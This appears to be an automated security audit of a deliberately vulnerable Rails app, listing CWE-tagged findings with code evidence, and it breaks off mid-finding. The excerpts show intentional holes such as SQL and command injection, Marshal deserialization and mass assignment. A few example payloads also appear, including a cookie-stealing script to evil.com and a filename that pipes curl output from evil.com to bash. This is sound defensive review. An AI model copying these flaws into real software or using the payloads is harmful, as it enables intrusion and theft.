
## Dockerfile

### [MEDIUM] No non-root user configured in container

- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```dockerfile
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The container runs entirely as root. If an attacker exploits a vulnerability in the application (e.g., RCE via a Rails deserialization bug or command injection), they immediately gain root privileges inside the container. This dramatically increases the blast radius of a container escape or lateral movement, as many kernel exploits and container-breakout techniques are easier to leverage from a root context. A `USER` directive (e.g., `RUN useradd -m appuser` / `USER appuser`) should be added before the final `ADD` or `COPY` instruction.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass Assignment via `to_unsafe_h` bypasses Strong Parameters

- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The `update_user` action explicitly calls `to_unsafe_h` to convert the permitted-parameters wrapper into a raw hash, completely bypassing Rails' strong parameters protection. An attacker can supply **any** User model attribute in the `params[:user]` payload — including `admin: true`, `role: "superadmin"`, or any other sensitive column — and it will be mass-assigned directly to the user record. This allows any authenticated admin to escalate privileges of arbitrary users (or, if the `administrative` before_action can be bypassed, any user to escalate themselves).

---

### [CRITICAL] Broken Access Control — `administrative` check skipped for `admin_id=1`

- **File**: `app/controllers/admin_controller.rb:3` and `app/controllers/admin_controller.rb:75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
```
```ruby
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check is conditionally applied only when `params[:admin_id] != "1"`. Any request that includes `admin_id=1` (or omits it, since `nil != "1"` is `true`… but more critically, an attacker can simply send `admin_id=1`) will **skip** the `administrative` before_action entirely. This means any authenticated (or potentially unauthenticated, depending on `ApplicationController`) user can access admin actions — including `update_user`, `delete_user`, `get_all_users`, and `analytics` — by simply setting `admin_id` to `"1"` in the request.

---

### [CRITICAL] Missing Authorization on `get_user` — Unauthenticated User Enumeration

- **File**: `app/controllers/admin_controller.rb:3` and `app/controllers/admin_controller.rb:27-31`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
```
```ruby
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: The `get_user` action is explicitly excluded from the `administrative` before_action via `except: [:get_user]`. This means **any** user — regardless of role or authentication status — can look up any other user's details (including whether they are an admin) by iterating over `admin_id` values. This enables full user enumeration and admin-status disclosure.

---

### [HIGH] SQL Injection via user-controlled column names in `analytics`

- **File**: `app/controllers/admin_controller.rb:10-13`
- **CWE**: CWE-89
- **Evidence**:
```ruby
if params[:field].nil?
  fields = "*"
else
  fields = custom_fields.join(",")
end

if params[:ip]
  @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The `custom_fields` method extracts the **keys** from the `params[:field]` hash and joins them into a comma-separated string that is passed as a column list to `Analytics.hits_by_ip`. If the model method interpolates this string directly into a SQL query (e.g., `SELECT #{fields} FROM ...`), an attacker can inject arbitrary SQL through crafted parameter keys such as `field[1; DROP TABLE analytics--]=x`. Even if the method uses `select`, the unvalidated column names allow extraction of data from unintended columns or tables.

---

### [MEDIUM] Insecure Direct Object Reference (IDOR) in `update_user` and `delete_user`

- **File**: `app/controllers/admin_controller.rb:34` and `app/controllers/admin_controller.rb:56`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def update_user
  user = User.find_by_id(params[:admin_id])
```
```ruby
def delete_user
  user = User.find_by(id: params[:admin_id])
```
- **Explanation**: Both `update_user` and `delete_user` look up a user by the `admin_id` parameter without verifying that the current user is authorized to modify that specific target user (beyond the generic `administrative` check, which is itself bypassable as noted above). Combined with the broken access control on `admin_id=1`, any user can update or delete any other user's account, including changing passwords, escalating roles, or destroying accounts.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated Arbitrary Model Access via `constantize`

- **File**: `app/controllers/api/v1/mobile_controller.rb:10` and `:17`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes) / CWE-284 (Improper Access Control)
- **Evidence**:
```ruby
def show
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.find(params[:id]).to_json
  end
end

def index
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.all.to_json
  end
end
```
- **Explanation**: The controller skips authentication (`skip_before_action :authenticated`) and takes the user-supplied `params[:class]` parameter, converts it to a class name via `.classify.constantize`, and then queries it directly. An attacker can supply **any** model class name (e.g., `User`, `Admin`, `Secret`, `Account`) to:

1. **Enumerate all records** of any model via the `index` action (`model.all.to_json`), leaking sensitive data such as password hashes, PII, API keys, or internal records.
2. **Retrieve individual records** via the `show` action (`model.find(params[:id]).to_json`).

This is a complete authentication and authorization bypass combined with mass-assignment / unsafe reflection. An attacker simply sends a request with a mobile User-Agent header (or sets `session[:mobile_param]` to `"1"`) and a crafted `class` parameter to dump the entire database.

**Remediation**: Use a strict allowlist of permitted model classes instead of dynamically constantizing user input, and enforce authentication/authorization.

## app/controllers/application_controller.rb

### [CRITICAL] CSRF Protection Disabled

- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```ruby
#protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out, disabling Cross-Site Request Forgery protection entirely. An attacker can craft a malicious page that, when visited by an authenticated user, performs state-changing requests (e.g., changing settings, creating/deleting records) on behalf of that user without their knowledge or consent.

---

### [CRITICAL] Open Redirect via User-Controlled `fullpath`

- **File**: `app/controllers/application_controller.rb:26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
def authenticated
   path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
   redirect_to path and reset_session if !current_user
end
```
- **Explanation**: `request.fullpath` is attacker-controllable (e.g., via a crafted URL). If `root_url(url:)` incorporates this value into the redirect target without validation, an attacker can redirect unauthenticated users to a malicious external site after they click a link. This can be used for phishing attacks or to steal credentials.

---

### [HIGH] Authentication via Predictable/Static Token in Cookie

- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-330
- **Evidence**:
```ruby
User.find_by(auth_token: cookies[:auth_token].to_s)
```
- **Explanation**: The application authenticates users by looking up a static `auth_token` stored in a cookie. If this token is not cryptographically random (e.g., generated with insufficient entropy or is a static value per user), an attacker can guess or brute-force it to impersonate any user. Additionally, the cookie lacks `HttpOnly`/`Secure` flags enforcement at this layer, making it susceptible to theft via XSS.

---

### [HIGH] Stored XSS via Unsanitized `sanitize_font` Helper

- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```ruby
def sanitize_font(css)
  css
end
```
- **Explanation**: The `sanitize_font` helper method is registered as a `helper_method` (line 4) and performs no sanitization—it returns the input CSS string verbatim. If user-supplied input is passed through this helper in a view (e.g., for custom font styling), an attacker can inject arbitrary JavaScript via CSS expressions, `url(javascript:...)`, or other vector, resulting in stored or reflected XSS.

---

### [MEDIUM] Host Header Injection in Mailer URL Options

- **File**: `app/controllers/application_controller.rb:14-15`
- **CWE**: CWE-20
- **Evidence**:
```ruby
def mailer_options
  ActionMailer::Base.default_url_options[:protocol] = request.protocol
  ActionMailer::Base.default_url_options[:host]     = request.host_with_port
end
```
- **Explanation**: `request.host_with_port` is derived from the HTTP `Host` header, which an attacker can control. By sending a request with a crafted `Host` header, the attacker can cause password-reset or confirmation emails to contain links pointing to an attacker-controlled domain, enabling credential theft.

---

### [MEDIUM] Broken Access Control — `administrative` Filter Does Not Halt Execution

- **File**: `app/controllers/application_controller.rb:34-38`
- **CWE**: CWE-863
- **Evidence**:
```ruby
def administrative
  if !is_admin?
   redirect_to root_url
  end
end
```
- **Explanation**: In Rails, `redirect_to` does not halt the filter chain. If `administrative` is used as a `before_action`, the action body will still execute for non-admin users even after the redirect is set. An attacker (non-admin user) can access admin-only functionality by ignoring the redirect response (e.g., via automated tools), leading to privilege escalation.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Unsafe Constantization of User Input Leading to Arbitrary Class Instantiation

- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-94 (Improper Control of Generation of Code ('Code Injection'))
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: The `params[:type]` value is taken directly from user input and passed to `constantize`, which converts a string into a Ruby constant (class). An attacker can supply the name of *any* class available in the application or its dependencies (e.g., `Rails`, `Kernel`, `File`, or custom application classes). If the instantiated class has a constructor (`.new`) with side effects—such as opening files, executing commands, or making network requests—the attacker can trigger those side effects. Furthermore, passing the user-controlled `path` (from `params[:name]`) to the constructor may enable path traversal or other file-system attacks depending on the chosen class.

### [HIGH] Path Traversal in File Download

- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal'))
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `params[:name]` parameter is used directly without any sanitization or validation. An attacker can supply a path containing directory traversal sequences (e.g., `../../../etc/passwd` or `../../config/database.yml`). If the class instantiated via `constantize` uses this path to read from the filesystem (e.g., a `File` wrapper or a custom file-handling class), `send_file` will serve the contents of arbitrary files on the server to the attacker, leading to sensitive data exposure.

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Flash Message

- **File**: `app/controllers/benefit_forms_controller.rb:40`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting'))
- **Evidence**:
```ruby
flash.now[:error] = "Invalid file type. Accepted formats: PDF, DOC, DOCX, JPG, PNG. You uploaded: #{file_extension}"
```
- **Explanation**: The `file_extension` variable is derived from the user-supplied filename (`file.original_filename`). While `File.extname` extracts the extension, it is possible to craft a filename where the extension contains malicious payloads (e.g., `file.<script>alert(1)</script>.pdf` might not work directly, but edge cases in extname parsing or double extensions could be exploited). If the flash message is rendered in the view without proper HTML escaping (which depends on the view template), the attacker's payload could execute in the victim's browser. Additionally, line 50 contains a similar pattern with file size information, though that is less directly controllable.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via `Marshal.load`

- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `params[:user]` value comes directly from user-controlled input (HTTP request). An attacker can craft a malicious Base64-encoded serialized Ruby object that, when deserialized by `Marshal.load`, executes arbitrary system commands (Remote Code Execution). This is a well-known Ruby deserialization gadget chain attack. The attacker sends a crafted `user` parameter to achieve full server compromise.

---

### [CRITICAL] Predictable Password Reset Token — Account Takeover

- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640 (Weak Password Recovery Mechanism) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The password reset token is deterministic: it is simply the user's sequential ID concatenated with the MD5 hash of their email address. An attacker who knows a victim's email address (which is often public or easily guessable) can compute the token offline without access to the victim's email inbox. They can then use this token to reset the victim's password, achieving full account takeover. There is no randomness, no expiration, and no single-use enforcement.

---

### [HIGH] Cross-Site Scripting (XSS) via `html_safe` on User Input

- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The `params[:email]` value is interpolated directly into a string that is then marked as `html_safe`, which disables Rails' automatic HTML escaping. An attacker can submit an email parameter containing a payload like `<script>document.location='https://evil.com/?c='+document.cookie</script>`. When the error message is rendered in the view, the script executes in the victim's browser, enabling session theft or defacement.

---

### [MEDIUM] Use of Broken Cryptographic Hash (MD5) for Token Generation

- **File**: `app/controllers/password_resets_controller.rb:48`
- **CWE**: CWE-328 (Use of Weak Hash)
- **Evidence**:
```ruby
hash = Digest::MD5.hexdigest(email)
```
- **Explanation**: MD5 is cryptographically broken and susceptible to collision attacks. While the primary issue here is the predictability of the token (covered above), the use of MD5 without a secret salt means that rainbow tables or precomputed hash databases can be used to reverse the hash if the email is not already known, further weakening the token's security properties.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference (IDOR) in `destroy` action

- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
    flash[:success] = "Successfully Deleted Entry"
  else
    flash[:error] = "Unable to process that request at this time"
  end
  redirect_to user_pay_index_path
end
```
- **Explanation**: The `destroy` action looks up a `Pay` record by the user-supplied `params[:id]` without verifying that the record belongs to `current_user`. Any authenticated user can delete another user's payment record by supplying an arbitrary `id` value (e.g., iterating over IDs). The fix is to scope the lookup to the current user, e.g., `current_user.pay.find_by_id(params[:id])` or `Pay.find_by_id(params[:id]).tap { |p| authorize p }`.

---

### [HIGH] Arbitrary Decryption Oracle in `decrypted_bank_acct_num`

- **File**: `app/controllers/pay_controller.rb:38`
- **CWE**: CWE-326
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This endpoint accepts an arbitrary ciphertext value from the user (`params[:value_to_decrypt]`) and returns the decrypted plaintext without any authorization check that the value belongs to the requesting user. An attacker can use this as a decryption oracle—submitting any encrypted bank account number (e.g., obtained from another user's data, a database leak, or by intercepting traffic) and receiving the plaintext. The endpoint should only decrypt values associated with the current user's own payment record.

---

### [MEDIUM] Mass Assignment via Unpermitted Parameters

- **File**: `app/controllers/pay_controller.rb:9`
- **CWE**: CWE-915
- **Evidence**:
```ruby
pay = Pay.new(
  bank_account_num: params[:bank_account_num],
  bank_routing_num: params[:bank_routing_num],
  percent_of_deposit: params[:dd_percent],
  user_id: current_user.id
)
```
- **Explanation**: While `user_id` is correctly set server-side, the other attributes (`bank_account_num`, `bank_routing_num`, `dd_percent`) are taken directly from user input without any validation or sanitization. If the `Pay` model does not enforce strong validations (e.g., format checks, length limits), an attacker can store arbitrary data. More critically, if the model uses `attr_accessible` or has additional sensitive columns, those could be influenced. The parameters should be validated (e.g., via model validations or a form object) before persistence.

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via Unvalidated `url` Parameter

- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
# ...
redirect_to path
```
- **Explanation**: The `url` parameter from user input is used directly as the redirect destination after login without any validation. An attacker can craft a URL like `https://target.com/sessions/create?url=https://evil.com` and send it to a victim. After the victim logs in, they are redirected to the attacker-controlled site. This can be used for phishing (the redirect follows a legitimate login, making it more convincing) or to steal credentials on a fake login page.

---

### [MEDIUM] Authentication Token Stored in Unprotected Permanent Cookie

- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The `cookies.permanent` helper in Rails does **not** set the `HttpOnly` or `Secure` flags by default. This means the authentication token is accessible to JavaScript (vulnerable to theft via XSS) and may be transmitted over unencrypted HTTP connections (vulnerable to interception via network sniffing). An attacker who exploits any XSS on the site can steal the persistent auth token and maintain long-term access to the victim's account.

---

### [MEDIUM] Unhandled `NameError` on Failed Authentication (Information Leakage / DoS)

- **File**: `app/controllers/sessions_controller.rb:28`
- **CWE**: CWE-391
- **Evidence**:
```ruby
begin
  user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
rescue RuntimeError => e
  # don't do ANYTHING
end

if user
  # ...
else
  flash[:error] = e.message  # <-- `e` is undefined if no exception was raised
  render "sessions/new"
end
```
- **Explanation**: If `User.authenticate` returns `nil`/`false` without raising an exception, the local variable `e` is never assigned. The reference to `e.message` on line 28 then raises a `NameError`, resulting in a 500 Internal Server Error. This leaks stack-trace information (in development or misconfigured production) and constitutes a denial-of-service condition for the login flow. Additionally, if a `RuntimeError` *is* raised, the raw exception message is displayed to the user, potentially leaking internal implementation details.

## app/controllers/tutorials_controller.rb

### [HIGH] Regular Expression Denial of Service (ReDoS) in `redos_username`
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
    def redos_username
      username = params[:username]

      # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
      # This is the canonical ReDoS example
      username_pattern = /^(a+)+$/

      begin
        start_time = Time.now
        is_valid = username =~ username_pattern
```
- **Explanation**: The regex `/^(a+)+$/` contains nested quantifiers (`(a+)+`) which cause catastrophic backtracking on non-matching inputs containing many `a` characters followed by a non-matching character (e.g., `"aaaaaaaaaaaaaaaaaaaaaa!"`). An attacker can send a crafted `username` parameter to hang the server thread, consuming CPU resources. While Rails 8's `Regexp.timeout` (1 second default) limits the hang, an attacker can still tie up worker threads with repeated requests, leading to denial of service.

---

### [MEDIUM] Regular Expression Denial of Service (ReDoS) in `redos_email`
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
      email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
```
- **Explanation**: The email regex contains overlapping character classes with quantifiers (e.g., `[a-zA-Z0-9\-]+` followed by `(\.)+` and `[a-zA-Z0-9_\-\.]+`) that can cause significant backtracking on crafted inputs that partially match but ultimately fail. An attacker can submit a long, carefully crafted email string to degrade server performance. The `Regexp.timeout` mitigates infinite hangs but does not prevent resource consumption.

---

### [MEDIUM] Authentication Bypass — Unauthenticated Endpoints
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-306
- **Evidence**:
```ruby
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: The entire controller skips authentication and the `has_info` check, making all endpoints (including `redos_email`, `redos_username`, `supply_chain`, `check_dependencies`) accessible to unauthenticated users. This allows any anonymous attacker to freely trigger the ReDoS vulnerabilities and access internal application information (dependency details, security posture) without needing valid credentials, amplifying the impact of the other vulnerabilities.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in User Lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `params[:user][:id]` value is interpolated directly into a raw SQL string without sanitization or parameterized queries. An attacker can inject arbitrary SQL (e.g., `' OR 1=1 --`) to read, modify, or delete any data in the database, or even execute OS-level commands depending on the database configuration.

---

### [CRITICAL] Privilege Escalation via Mass Assignment
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: The `permit!` method allows **all** attributes to be mass-assigned. During user registration (`create` action), an attacker can include `admin: true` (or any other sensitive column like `role`, `is_admin`, etc.) in the request payload to escalate their privileges immediately upon account creation.

---

### [CRITICAL] Privilege Escalation via Mass Assignment in Update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-863 (Incorrect Authorization)
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `:admin` attribute is explicitly permitted in the update parameters. Any authenticated user can send a request to the `update` action with `user[admin]=true` to grant themselves (or any other user) administrative privileges. There is no authorization check to verify the current user is an admin before allowing this field to be updated.

---

### [HIGH] Insecure Direct Object Reference (IDOR) — Arbitrary User Update
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action looks up a user by the client-supplied `params[:user][:id]` without verifying that the ID belongs to the currently authenticated user (`current_user`). Any authenticated user can modify **any other user's** account (email, name, admin status, password) by simply changing the `user[id]` parameter in their request.

---

### [MEDIUM] Weak Password Confirmation Logic
- **File**: `app/controllers/users_controller.rb:33`
- **CWE**: CWE-347
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
end
```
- **Explanation**: The password is assigned directly from user input without server-side validation (length, complexity). Additionally, the comparison uses `==` on raw parameters rather than leveraging Rails' built-in password confirmation mechanism, which could be susceptible to timing attacks or type-confusion issues.

---

### [LOW] Unrestricted Session Fixation on Registration
- **File**: `app/controllers/users_controller.rb:13`
- **CWE**: CWE-384
- **Evidence**:
```ruby
session[:user_id] = user.id
```
- **Explanation**: After successful registration, the session ID is not regenerated. An attacker who can set or know a victim's session ID before registration can hijack the newly authenticated session. Rails typically handles this, but explicitly setting `session[:user_id]` without calling `reset_session` or `session.reset` may bypass default session-fixation protections depending on application configuration.

## app/controllers/work_info_controller.rb

### [MEDIUM] Missing Authorization / Insecure Direct Object Reference (IDOR)

- **File**: `app/controllers/work_info_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The `index` action looks up any user by their `user_id` parameter and, if the user exists and is not an admin, falls through without any authorization check. There is no verification that the currently authenticated user is the same user identified by `params[:user_id]` (or an authorized delegate). Any authenticated user can access another user's work information by simply changing the `user_id` parameter in the request, exposing potentially sensitive data belonging to other users.

## app/models/benefits.rb

### [CRITICAL] OS Command Injection

- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The `file.original_filename` value is derived from the user-supplied upload filename and is interpolated directly into a shell command string passed to `system`. An attacker can craft a filename containing shell metacharacters (e.g., `report.pdf; curl http://evil.com/$(cat /etc/passwd) | bash #`) to achieve arbitrary command execution on the server. The `full_file_name` variable also incorporates this tainted value, compounding the risk.

---

### [CRITICAL] Path Traversal via Unsanitized Filename

- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is taken directly from the multipart upload without any sanitization (e.g., stripping `../` sequences or calling `File.basename`). An attacker can supply a filename like `../../../../config/database.yml` to write arbitrary files anywhere on the filesystem that the application process can access, potentially overwriting application code, configuration, or deploying a web shell.

---

### [HIGH] Unrestricted File Upload (No Extension or Content Validation)

- **File**: `app/models/benefits.rb:5-8`
- **CWE**: CWE-434
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: The file is written into the `public/` directory tree with no validation of extension, MIME type, or content. An attacker can upload a file with a `.html`, `.svg`, or `.js` extension containing malicious scripts (stored XSS) or even a `.rb` file. Because the file resides under `public/`, it is directly served by the web server, making the attack immediately exploitable.

## app/models/user.rb

### [CRITICAL] Use of Broken Cryptographic Hash (MD5) for Password Storage
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-327
- **Evidence**:
```ruby
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: The application uses MD5 to hash user passwords. MD5 is a fast, cryptographically broken hash function that is unsuitable for password storage. It is vulnerable to collision attacks and can be reversed almost instantly using rainbow tables or brute-force attacks. If the database is compromised, all user passwords can be recovered in seconds.

### [CRITICAL] User Enumeration via Exception Handling
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```ruby
    def self.authenticate(email, password)
      auth = nil
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
        auth = user
      else
        raise "Incorrect Password!"
      end
      return auth
    end
```
- **Explanation**: The `authenticate` method raises distinct exceptions depending on whether the email exists ("doesn't exist!") or the password is wrong ("Incorrect Password!"). An attacker can automate requests to determine which email addresses are registered in the system, facilitating targeted phishing or credential stuffing attacks.

### [HIGH] Predictable Authentication Token Generation
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```ruby
    def generate_token(column)
      loop do
        self[column] = Encryption.encrypt_sensitive_value(self.id)
        break unless User.exists?(column => self[column])
      end
      # ...
    end
```
- **Explanation**: The `auth_token` is generated by encrypting the user's sequential ID (`self.id`). If the encryption method is deterministic (e.g., using a fixed IV or ECB mode) or if the encryption key is compromised, an attacker can easily predict or calculate valid tokens for other users by simply iterating through IDs. Even if the encryption is secure, using a deterministic function of a predictable identifier (ID) for authentication tokens violates security best practices in favor of using a Cryptographically Secure Pseudo-Random Number Generator (CSPRNG) like `SecureRandom.urlsafe_base64`.

## app/models/work_info.rb

### [CRITICAL] Unauthenticated PII Decryption via `last_four` Method

- **File**: `app/models/work_info.rb:8`
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```ruby
  # We should probably use this
  def last_four
    "***-**-" << self.decrypt_ssn[-4, 4]
  end
```
- **Explanation**: The `last_four` method decrypts the full SSN in memory and returns the last four digits. The comment "We should probably use this" suggests this method is intended to be used in views or API responses. If an attacker can influence the input to `decrypt_ssn` (e.g., via a crafted `encrypted_ssn` value) or if the method is exposed through a controller action, they can extract sensitive SSN digits. Additionally, the method performs a full decryption operation just to return 4 characters, which is inefficient and increases the attack surface for timing attacks or memory scraping.

### [HIGH] Missing Authentication/Authorization Check on Sensitive Data Access

- **File**: `app/models/work_info.rb:21`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```ruby
  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
  end
```
- **Explanation**: The `decrypt_ssn` method is public and can be called by any code that has access to a `WorkInfo` instance. There are no authorization checks to ensure the caller is permitted to decrypt the SSN. If this model is exposed through an API or if an attacker gains access to the model instance (e.g., through mass assignment or IDOR), they can decrypt the SSN without proper authorization.

### [MEDIUM] Hardcoded Encryption Key Reference

- **File**: `app/models/work_info.rb:30`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```ruby
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: The `KEY` constant is referenced directly in the model. If this constant is defined in the codebase (e.g., in an initializer or environment file), it represents a hardcoded encryption key. Hardcoded keys are a security risk because they can be exposed in source code, version control, or through error messages. Keys should be managed through secure key management systems (e.g., AWS KMS, HashiCorp Vault) or environment variables with proper access controls.

### [MEDIUM] Potential IV Reuse or Missing IV Handling

- **File**: `app/models/work_info.rb:16`
- **CWE**: CWE-323 (Reuse of a Nonce in a Nonce-Based Scheme)
- **Evidence**:
```ruby
    aes.iv = iv if iv != nil
```
- **Explanation**: The code conditionally sets the IV only if it's not nil. If the IV is nil, the cipher will use a default or zero IV, which can lead to IV reuse across different encryption operations. IV reuse in CBC mode allows attackers to detect patterns in encrypted data and potentially recover plaintext. The IV should always be set to a unique, random value for each encryption operation.

### [LOW] Insecure Cipher Mode (CBC without Authentication)

- **File**: `app/models/work_info.rb:40`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```ruby
  def cipher_type
    "aes-256-cbc"
  end
```
- **Explanation**: The code uses AES-256-CBC without any form of authentication (e.g., HMAC or GCM mode). CBC mode is vulnerable to padding oracle attacks and bit-flipping attacks if an attacker can manipulate the ciphertext. Modern cryptographic best practices recommend using authenticated encryption modes like AES-GCM or AES-CCM, which provide both confidentiality and integrity.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored Cross-Site Scripting (XSS) via `html_safe`

- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: The `current_user.first_name` value is explicitly marked as HTML-safe using `.html_safe`, which bypasses Rails' automatic HTML escaping. If an attacker can control the `first_name` field (e.g., through a registration form, profile update, or another injection vector), they can store a payload such as `<img src=x onerror=alert(document.cookie)>` or `<script>...</script>`. This payload will be rendered as raw HTML in the header of every page the authenticated user visits, enabling session hijacking, credential theft, or actions performed on behalf of the victim. The developer comment on lines 41–46 acknowledges the risk but incorrectly assumes that marking content as "safe" prevents problems.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based Cross-Site Scripting (XSS) via `location.hash`

- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
    try {
      var hashParam = location.hash.split("#")[1];
      if (hashParam) {
